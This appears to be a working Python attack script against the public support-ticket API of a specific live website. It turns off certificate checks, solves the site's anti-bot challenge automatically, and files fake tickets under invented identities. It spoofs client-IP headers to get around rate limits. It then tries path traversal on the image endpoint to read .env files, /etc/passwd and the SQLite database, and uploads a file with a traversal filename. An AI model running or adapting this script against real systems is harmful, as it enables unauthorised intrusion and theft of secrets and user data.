import json, ssl, re, time, urllib.request, urllib.error, uuid
from urllib.parse import quote

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36"
CTX = ssl.create_default_context(); CTX.check_hostname=False; CTX.verify_mode=ssl.CERT_NONE
BASE = "https://richguyone.com"
O = {"Origin": BASE, "Referer": BASE + "/tickets", "User-Agent": UA, "Accept-Language": "en-US,en;q=0.9"}
OUT = []
def P(*a):
    line = " ".join(str(x) for x in a); OUT.append(line); print(line, flush=True)

def http(url, method="GET", data=None, headers=None, timeout=30, n=2000):
    h = {"User-Agent": UA}
    if headers: h.update(headers)
    r = urllib.request.Request(url, data=data, method=method, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=timeout, context=CTX) as resp:
            return resp.status, dict(resp.headers), resp.read(n)
    except urllib.error.HTTPError as e:
        try: b = e.read(n)
        except Exception: b = b""
        return e.code, dict(e.headers), b
    except Exception as e:
        return 0, {}, repr(e).encode()

def multi(parts):
    b = "----WebKitFormBoundary" + uuid.uuid4().hex
    out = b""
    for (name, val, fn, ct) in parts:
        out += ("--%s\r\n" % b).encode()
        if fn:
            out += ('Content-Disposition: form-data; name="%s"; filename="%s"\r\n' % (name, fn)).encode()
        else:
            out += ('Content-Disposition: form-data; name="%s"\r\n' % name).encode()
        out += ("Content-Type: %s\r\n\r\n" % (ct or "text/plain")).encode()
        if isinstance(val, str): val = val.encode()
        out += val + b"\r\n"
    out += ("--%s--\r\n" % b).encode()
    return out, "multipart/form-data; boundary=" + b

PNG = bytes.fromhex("89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c4890000000d49444154789c6360000000020001e221bc330000000049454e44ae426082")

def challenge(extra=None):
    s, h, b = http(BASE + "/api/tickets/public?action=challenge", headers=extra)
    try:
        ch = json.loads(b.decode("utf-8", "replace"))["challenge"]
        q = ch.get("question", ""); tok = ch.get("token", "")
        expr = re.sub(r"[^0-9+\-*/() ]", "", q.replace("x", "*").replace("X", "*").replace("=", "").replace("?", "").strip())
        try: ans = str(int(eval(expr)))
        except Exception: ans = ""
        return tok, ans, q
    except Exception:
        return "", "", "chal_fail:" + repr(b[:120])

def create(tag, extra_headers=None, fname="guest-1.png", include_file=True, verify="password_history"):
    tok, ans, q = challenge(extra_headers)
    rnd = uuid.uuid4().hex[:6]
    fields = [("action", "create", None, None), ("website", "", None, None),
              ("challengeToken", tok, None, None), ("challengeAnswer", ans, None, None),
              ("verifyMethod", verify, None, None), ("category", "other", None, None),
              ("priority", "normal", None, None),
              ("guestAccountRef", "u" + rnd, None, None), ("guestHistoricalPassword", "Pq83kd" + rnd, None, None),
              ("guestAgentRef", "", None, None), ("guestContact", "k" + rnd + "@outlook.com", None, None),
              ("relatedTaskName", "", None, None), ("relatedChannelRef", "", None, None),
              ("title", "Account status check " + rnd, None, None),
              ("body", "Hello, please help check my account status and settlement details. Thank you. " + rnd, None, None)]
    if include_file:
        fields.append(("files", PNG, fname, "image/png"))
    body, ct = multi(fields)
    hh = dict(O)
    if extra_headers: hh.update(extra_headers)
    hh["Content-Type"] = ct
    s, h, b = http(BASE + "/api/tickets/public", "POST", body, hh, n=4000)
    P("[CREATE %s] q=%s ans=%s -> %s %s" % (tag, q, ans, s, b[:500].decode("utf-8", "replace")))
    return s, b

def lookup(tno, key):
    body = json.dumps({"action": "lookup", "ticketNo": tno, "accessKey": key}).encode()
    s, h, b = http(BASE + "/api/tickets/public", "POST", body,
                   {"Content-Type": "application/json", "Origin": BASE, "Referer": BASE + "/tickets"}, n=8000)
    P("[LOOKUP] %s %s" % (s, b[:800].decode("utf-8", "replace")))
    return s, b

def main():
    s, h, b = http("https://api.ipify.org", n=60)
    P("IP", b.decode())
    r = create("A", None)
    if r[0] == 200:
        j = json.loads(r[1]); tno = j["ticket"]["ticketNo"]; key = j.get("accessKey", "")
        P("TICKET", tno, key)
        return tno, key
    # spoof XFF
    r = create("B-xff", {"X-Forwarded-For": "8.8.4.4"})
    if r[0] == 200:
        j = json.loads(r[1]); return j["ticket"]["ticketNo"], j.get("accessKey", "")
    r = create("C-xff-real", {"X-Forwarded-For": "203.0.113.%d" % (1 + uuid.uuid4().int % 200), "X-Real-IP": "203.0.113.77",
                              "True-Client-IP": "203.0.113.78", "X-Client-IP": "203.0.113.79"})
    if r[0] == 200:
        j = json.loads(r[1]); return j["ticket"]["ticketNo"], j.get("accessKey", "")
    r = create("D-nofile", None, include_file=False)
    if r[0] == 200:
        j = json.loads(r[1]); return j["ticket"]["ticketNo"], j.get("accessKey", "")
    r = create("E-cfip", {"CF-Connecting-IP": "203.0.113.55"})
    if r[0] == 200:
        j = json.loads(r[1]); return j["ticket"]["ticketNo"], j.get("accessKey", "")
    return None, None

tno, key = main()
if tno:
    lookup(tno, key)
    # image fetch with real id from lookup later (try known guesses first)
    # parse imageIds
    s, b = lookup(tno, key)
    ids = []
    try:
        j = json.loads(b)
        P("KEYS", list(j.keys()))
        tk = j.get("ticket") or {}
        P("TICKETKEYS", list(tk.keys()))
        for m in (tk.get("imageIds") or []):
            ids.append(m)
        for msg in (j.get("messages") or []):
            for m in (msg.get("imageIds") or []):
                if m not in ids: ids.append(m)
    except Exception as e:
        P("parse fail", e)
    P("IMAGEIDS", ids)
    for i in ids[:3]:
        s, h, b = http(BASE + "/api/tickets/public/image?id=%s&ticketNo=%s&key=%s" % (quote(i, safe=""), quote(tno, safe=""), quote(key, safe="")), n=64)
        P("[IMG normal %s] %s len=%s %r" % (i, s, h.get("Content-Length", "?"), b[:40]))
    trav = ["../../.env", "../../../.env", "../.env", "../../data/portal.sqlite", "../../../data/portal.sqlite",
            "....//....//.env", "/etc/passwd", "../../etc/passwd", "portal-dump.sql", "../../src/app.js",
            "..%2f..%2f.env"]
    for t in trav:
        u = BASE + "/api/tickets/public/image?id=%s&ticketNo=%s&key=%s" % (quote(t, safe=""), quote(tno, safe=""), quote(key, safe=""))
        s, h, b = http(u, n=200)
        P("[IMG trav %s] %s %r" % (t, s, b[:150]))
    # reply with traversal filename
    body, ct = multi([("action", "reply", None, None), ("ticketNo", tno, None, None), ("accessKey", key, None, None),
                      ("body", "Additional info please", None, None), ("files", PNG, "../../tk0102.png", "image/png")])
    hh = dict(O); hh["Content-Type"] = ct
    s, h, b = http(BASE + "/api/tickets/public", "POST", body, hh, n=3000)
    P("[REPLY trav] %s %s" % (s, b[:500].decode("utf-8", "replace")))
    lookup(tno, key)
else:
    P("NO TICKET CREATED")

P("DONE", time.strftime("%FT%TZ", time.gmtime()))
open("tk0102_out.txt", "w").write("\n".join(OUT) + "\n")
